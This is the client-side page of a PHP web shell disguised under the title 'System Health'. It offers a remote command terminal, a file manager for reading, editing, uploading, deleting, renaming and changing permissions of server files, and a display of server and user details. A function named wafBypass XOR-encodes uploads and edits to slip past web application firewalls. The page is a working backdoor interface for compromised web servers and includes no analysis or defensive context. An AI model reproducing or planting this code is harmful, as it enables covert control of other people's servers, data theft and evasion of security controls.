        <span class="navbar-brand text-white"><i class="fas fa-shield-alt text-primary me-2"></i>System Health</span>
        <div class="d-flex gap-2">
            <button class="btn btn-outline-secondary" onclick="goHome()"><i class="fas fa-home"></i></button>
            <button class="btn btn-outline-secondary" onclick="toggleTerm()"><i class="fas fa-terminal"></i></button>
        </div>
    </div>
</nav>

<div class="container-fluid path-wrapper">
    <div class="sys-info-box">
        <div style="color:#eee; font-weight:bold; margin-bottom:8px;">Server: <span class="text-info"><?php echo php_uname(); ?></span></div>
        <div>User: <span class="text-success"><?php echo get_current_user(); ?></span> | PHP: <span class="text-warning"><?php echo phpversion(); ?></span></div>
    </div>

    <div id="term-panel">
        <div class="term-body" id="term-out"><div style="color:#6a9955;"># Shell Ready (V65 Hybrid)</div></div>
        <div class="term-input"><span style="color:#c586c0; margin-right:8px;">&#10140;</span><input type="text" id="term-cmd" placeholder="Command..." autocomplete="off"></div>
    </div>

    <div class="path-bar">
        <button class="btn btn-sm btn-outline-secondary me-3" onclick="loadDir('..')"><i class="fas fa-level-up-alt"></i></button>
        <div id="path-txt" class="flex-grow-1">/</div>
    </div>
</div>

<div class="container-fluid">
    <div class="card bg-dark border-secondary">
        <div class="card-header border-bottom border-secondary d-flex justify-content-between py-3">
            <span class="text-white fw-bold">File Manager</span>
            <div class="input-group" style="max-width: 400px;">
                <input type="file" id="uploadInput" class="form-control form-control-sm bg-dark text-light border-secondary">
                <button class="btn btn-sm btn-outline-primary" onclick="uploadFile()">Upload</button>
            </div>
        </div>
        <div class="table-responsive">
            <table class="table table-hover align-middle">
                <thead><tr><th class="ps-3">Name</th><th>Size</th><th class="text-center">Perms</th><th>Modified</th><th class="text-end pe-4">Actions</th></tr></thead>
                <tbody id="fileList"></tbody>
            </table>
        </div>
    </div>
</div>

<div class="modal fade" id="editModal" tabindex="-1" data-bs-backdrop="static">
    <div class="modal-dialog modal-xl modal-dialog-centered">
        <div class="modal-content bg-dark border-secondary">
            <div class="modal-header border-secondary">
                <h6 class="modal-title text-white" id="editFileName">Editor</h6>
                <div class="d-flex gap-2">
                    <button class="btn btn-sm btn-outline-secondary" data-bs-dismiss="modal">Cancel</button>
                    <button class="btn btn-sm btn-outline-primary" onclick="saveFile()">Save</button>
                </div>
            </div>
            <div class="modal-body p-0"><div id="editor-container"></div></div>
        </div>
    </div>
</div>

<script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/js/bootstrap.bundle.min.js"></script>
<script>
    let currentPath = '', currentFile = '';
    let editor = null;
    const editModal = new bootstrap.Modal(document.getElementById('editModal'));

    function wafBypass(b64Data) {
        const key = "xshikata";
        let out = "";
        for (let i = 0; i < b64Data.length; i++) {
            out += String.fromCharCode(b64Data.charCodeAt(i) ^ key.charCodeAt(i % key.length));
        }
        return btoa(out);
    }

    async function api(action, path, method='GET', extraHeaders={}, body=null) {
        let headers = { 
            'X-Auth': '<?php echo $KEY; ?>',
            'X-Action': action, 
            'X-Path': btoa(unescape(encodeURIComponent(path))), 
            ...extraHeaders 
        };
        return fetch(window.location.href, { method, headers, body });
    }

    function goHome() { loadDir('__HOME__'); }

    function getIcon(name) {
        let ext = name.split('.').pop().toLowerCase();
        if(ext === 'php') return '<i class="fab fa-php icon-file"></i>';
        if(ext === 'js') return '<i class="fab fa-js icon-file"></i>';
        if(ext === 'css') return '<i class="fab fa-css3-alt icon-file"></i>';
        if(['zip','rar','tar','gz'].includes(ext)) return '<i class="fas fa-file-archive icon-file"></i>';
        if(['jpg','png','gif','svg'].includes(ext)) return '<i class="fas fa-file-image icon-file"></i>';
        return '<i class="fas fa-file icon-file"></i>';
    }

    function loadDir(path) {
        let target = currentPath;
        if (path === '__HOME__') target = '__HOME__';
        else if (path === '..') {
            if (target && target !== '/' && target.includes('/')) { target = target.substring(0, target.lastIndexOf('/')); }
            if(target === '') target = '/';
        } else if (path !== '') { target = (target === '/') ? '/' + path : target + '/' + path; }

        api('list', target).then(r => r.json()).then(res => {
            currentPath = res.path; 
            document.getElementById('path-txt').innerText = res.path; 
            
            const tbody = document.getElementById('fileList'); tbody.innerHTML = '';
            if (!res.items.length) { tbody.innerHTML = '<tr><td colspan="5" class="text-center py-5 text-secondary">Empty</td></tr>'; return; }
            
            res.items.forEach(f => {
                let isDir = f.type === 'dir'; 
                let icon = isDir ? '<i class="fas fa-folder icon-dir"></i>' : getIcon(f.name);
                let click = isDir ? `loadDir('${f.name}')` : `openEditor('${f.name}')`; 
                let pClass = f.write ? 'writable' : 'readonly';
                let textClass = isDir ? 'text-folder' : 'text-file';
                
                tbody.innerHTML += `<tr>
                    <td class="ps-3"><a onclick="${click}" class="${textClass}">${icon} ${f.name}</a></td>
                    <td class="text-secondary">${f.size}</td>
                    <td class="text-center"><span onclick="chmodItem('${f.name}', '${f.perm}')" class="badge-perm ${pClass}">${f.perm}</span></td>
                    <td class="text-secondary">${f.date}</td>
                    <td class="text-end pe-4">
                        <button class="action-btn" onclick="openRename('${f.name}')"><i class="fas fa-pen"></i></button>
                        <button class="action-btn text-danger" onclick="deleteItem('${f.name}')"><i class="fas fa-trash"></i></button>
                    </td>
                </tr>`;
            });
        });
    }
    
    function openEditor(name) { 
        currentFile = (currentPath === '/') ? '/' + name : currentPath + '/' + name; 
        api('read', currentFile).then(r => r.text()).then(txt => { 
            document.getElementById('editFileName').innerText = name;
            if(!editor) {
                editor = ace.edit("editor-container");
                editor.setTheme("ace/theme/monokai"); 
                editor.session.setMode("ace/mode/php"); 
                editor.setFontSize(14);
            }
            editor.setValue(txt, -1); editModal.show(); 
        }); 
    }
    
    function saveFile() { 
        let content = editor.getValue(); 
        let encodedBase64 = btoa(unescape(encodeURIComponent(content))); 
        let securePayload = wafBypass(encodedBase64); 
        
        api('save', currentFile, 'PUT', {'X-Encode': 'waf_bypass'}, securePayload).then(r => r.text()).then(m => { 
            alert(m); editModal.hide(); loadDir(''); 
        }); 
    }

    function uploadFile() { 
        let input = document.getElementById('uploadInput'); 
        if(!input.files.length) return;
        
        let file = input.files[0];
        let path = currentPath ? currentPath + '/' + file.name : file.name; 
        if(currentPath === '/') path = '/' + file.name; 
        
        let reader = new FileReader();
        reader.onload = function(e) {
            let base64Content = e.target.result.split(',')[1];
            let securePayload = wafBypass(base64Content);
            
            api('upload', path, 'PUT', {'X-Encode': 'waf_bypass'}, securePayload)
                .then(r => r.text())
                .then(m => { alert(m); input.value=''; loadDir(''); });
        };
        reader.readAsDataURL(file);
    }

    function deleteItem(name) { 
        if(confirm(`Delete ${name}?`)) { 
            let path = (currentPath === '/') ? '/' + name : currentPath + '/' + name; 
            api('delete', path, 'DELETE').then(r => r.text()).then(m => { alert(m); loadDir(''); }); 
        } 
    }
    
    function openRename(name) {
        let newName = prompt("Rename to:", name);
        if(newName && newName !== name) {
            let path = (currentPath === '/') ? '/' + name : currentPath + '/' + name; 
            api('rename', path, 'GET', {'X-Data': btoa(newName)}).then(r => r.text()).then(m => { alert(m); loadDir(''); });
        }
    }
    
    function chmodItem(name, p) { 
        let n = prompt("Chmod:", "0"+p); 
        if(n) { 
            let path = (currentPath === '/') ? '/' + name : currentPath + '/' + name; 
            api('chmod', path, 'GET', {'X-Data': n}).then(r => r.text()).then(m => { alert(m); loadDir(''); }); 
        } 
    }

    function toggleTerm() {
        let p = document.getElementById('term-panel');
        p.style.display = (p.style.display === 'none' || p.style.display === '') ? 'block' : 'none';
        if(p.style.display === 'block') document.getElementById('term-cmd').focus();
    }

    document.getElementById('term-cmd').addEventListener('keypress', function (e) {
        if (e.key === 'Enter') {
            let cmd = this.value; if(!cmd) return;
            let outDiv = document.getElementById('term-out');
            outDiv.innerHTML += `<div><span style="color:#c586c0;">&#10140;</span> ${cmd}</div>`;
            this.value = ''; outDiv.scrollTop = outDiv.scrollHeight;
            
            api('cmd', currentPath, 'GET', { 'X-Cmd': btoa(cmd) }).then(r => r.text()).then(res => { 
                outDiv.innerHTML += `<div style="color:#9cdcfe; margin-bottom:10px;">${res}</div>`; 
                outDiv.scrollTop = outDiv.scrollHeight; 
                loadDir('');
            });
        }
    });

    loadDir('');
</script>
</body>
</html>
